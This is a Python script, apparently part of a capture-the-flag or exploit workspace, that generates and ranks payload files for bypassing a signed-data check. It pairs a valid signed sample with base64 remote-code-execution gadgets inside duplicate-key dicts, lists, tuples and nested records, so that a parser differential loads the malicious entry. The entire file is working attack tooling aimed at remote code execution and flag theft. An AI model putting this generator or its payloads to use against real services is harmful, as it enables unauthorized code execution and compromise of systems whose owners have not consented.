#!/usr/bin/env python3
"""Build a compact queue for Python-literal inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-python-literal-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def s(value: bytes) -> bytes:
    return repr(value.decode("ascii")).encode("ascii")


def b(value: bytes) -> bytes:
    return repr(value).encode("ascii")


def pair(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes, bytes_mode: bool = False) -> bytes:
    key = b if bytes_mode else s
    val = b if bytes_mode else s
    return key(payload_key) + b": " + val(b64_value) + b", " + key(digest_key) + b": " + val(digest_value)


def dict_lit(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes, bytes_mode: bool = False) -> bytes:
    return b"{" + pair(payload_key, digest_key, b64_value, digest_value, bytes_mode=bytes_mode) + b"}"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"dict_duplicate_valid_then_rce", "list_valid_then_rce", "nested_active_next"}:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "bytes" in pattern or "full_inner" in pattern:
        value += 25
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"literal_type:{rec.get('literal_type')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_dict = dict_lit(payload_key, digest_key, valid_b64, valid_digest)
        rce_dict = dict_lit(payload_key, digest_key, rce_b64, valid_digest)
        valid_bytes_dict = dict_lit(payload_key, digest_key, valid_b64, valid_digest, bytes_mode=True)
        rce_bytes_dict = dict_lit(payload_key, digest_key, rce_b64, valid_digest, bytes_mode=True)
        rows.extend(
            [
                ("dict_duplicate_valid_then_rce", fieldset, "str", b"{" + pair(payload_key, digest_key, valid_b64, valid_digest) + b", " + pair(payload_key, digest_key, rce_b64, valid_digest) + b"}"),
                ("dict_duplicate_rce_then_valid", fieldset, "str", b"{" + pair(payload_key, digest_key, rce_b64, valid_digest) + b", " + pair(payload_key, digest_key, valid_b64, valid_digest) + b"}"),
                ("bytes_dict_duplicate_valid_then_rce", fieldset, "bytes", b"{" + pair(payload_key, digest_key, valid_b64, valid_digest, bytes_mode=True) + b", " + pair(payload_key, digest_key, rce_b64, valid_digest, bytes_mode=True) + b"}"),
                ("bytes_dict_duplicate_rce_then_valid", fieldset, "bytes", b"{" + pair(payload_key, digest_key, rce_b64, valid_digest, bytes_mode=True) + b", " + pair(payload_key, digest_key, valid_b64, valid_digest, bytes_mode=True) + b"}"),
                ("list_valid_then_rce", fieldset, "list", b"[" + valid_dict + b", " + rce_dict + b"]"),
                ("list_rce_then_valid", fieldset, "list", b"[" + rce_dict + b", " + valid_dict + b"]"),
                ("tuple_valid_then_rce", fieldset, "tuple", b"(" + valid_dict + b", " + rce_dict + b")"),
                ("tuple_rce_then_valid", fieldset, "tuple", b"(" + rce_dict + b", " + valid_dict + b")"),
                (
                    "nested_active_next",
                    fieldset,
                    "dict",
                    b"{'current': " + valid_dict + b", 'next': " + rce_dict + b", 'active': 'next'}",
                ),
                (
                    "nested_active_current",
                    fieldset,
                    "dict",
                    b"{'next': " + rce_dict + b", 'current': " + valid_dict + b", 'active': 'current'}",
                ),
                ("bytes_list_valid_then_rce", fieldset, "bytes_list", b"[" + valid_bytes_dict + b", " + rce_bytes_dict + b"]"),
                ("bytes_list_rce_then_valid", fieldset, "bytes_list", b"[" + rce_bytes_dict + b", " + valid_bytes_dict + b"]"),
            ]
        )
    rows.extend(
        [
            ("full_inner_dict_valid_then_rce", "inner", "str", b"{'save': " + s(valid_b64 + valid_digest) + b", 'next': " + s(rce_b64 + valid_digest) + b"}"),
            ("full_inner_dict_rce_then_valid", "inner", "str", b"{'save': " + s(rce_b64 + valid_digest) + b", 'next': " + s(valid_b64 + valid_digest) + b"}"),
            ("full_inner_bytes_valid_then_rce", "inner", "bytes", b"{b'save': " + b(valid_b64 + valid_digest) + b", b'next': " + b(rce_b64 + valid_digest) + b"}"),
            ("full_inner_bytes_rce_then_valid", "inner", "bytes", b"{b'save': " + b(rce_b64 + valid_digest) + b", b'next': " + b(valid_b64 + valid_digest) + b"}"),
            ("full_inner_list_valid_then_rce", "inner", "list", b"[" + s(valid_b64 + valid_digest) + b", " + s(rce_b64 + valid_digest) + b"]"),
            ("full_inner_list_rce_then_valid", "inner", "list", b"[" + s(rce_b64 + valid_digest) + b", " + s(valid_b64 + valid_digest) + b"]"),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, literal_type, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{literal_type}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_python_literal",
                    "rce_variant": variant_name,
                    "literal_type": literal_type,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE base64 are encoded as Python literals: duplicate dict keys, bytes keys, lists, tuples, nested active records, or full-inner literal values",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_python_literal_rank"] = idx
        rec["inner_python_literal_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "literal_types": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("literal_types", str(rec.get("literal_type"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
